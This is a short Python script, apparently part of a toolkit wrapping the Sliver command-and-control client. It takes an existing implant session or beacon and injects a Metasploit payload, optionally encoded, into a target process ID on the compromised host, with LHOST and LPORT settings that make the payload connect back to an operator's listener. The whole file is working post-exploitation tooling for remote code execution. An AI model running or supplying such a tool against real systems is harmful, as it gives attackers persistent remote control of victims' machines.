#!/usr/bin/env python3
"""Execute a Metasploit payload in a remote process."""

import argparse, asyncio, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from tools._client import get_client, interact_session, interact_beacon

def build_parser():
    p = argparse.ArgumentParser(description="Execute a Metasploit payload in a remote process.")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--implant-id", required=True, help="Session or beacon ID")
    p.add_argument("--implant-type", default="session", choices=["session", "beacon"])
    p.add_argument("--payload", required=True, help="MSF payload")
    p.add_argument("--lhost", required=True, help="LHOST")
    p.add_argument("--lport", required=True, type=int, help="LPORT")
    p.add_argument("--pid", required=True, type=int, help="Target process ID")
    p.add_argument("--encoder", default="", help="MSF encoder")
    p.add_argument("--iterations", type=int, default=1, help="Encoder iterations (default: 1)")
    return p

async def run(args):
    client = await get_client(args.config) if args.config else await get_client()
    if args.implant_type == "session":
        interactive = await interact_session(client, args.implant_id)
    else:
        interactive = await interact_beacon(client, args.implant_id)
    await interactive.msf_remote(
        payload=args.payload, lhost=args.lhost, lport=args.lport,
        encoder=args.encoder, iterations=args.iterations, pid=args.pid,
    )
    print(json.dumps({"status": "executed"}))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
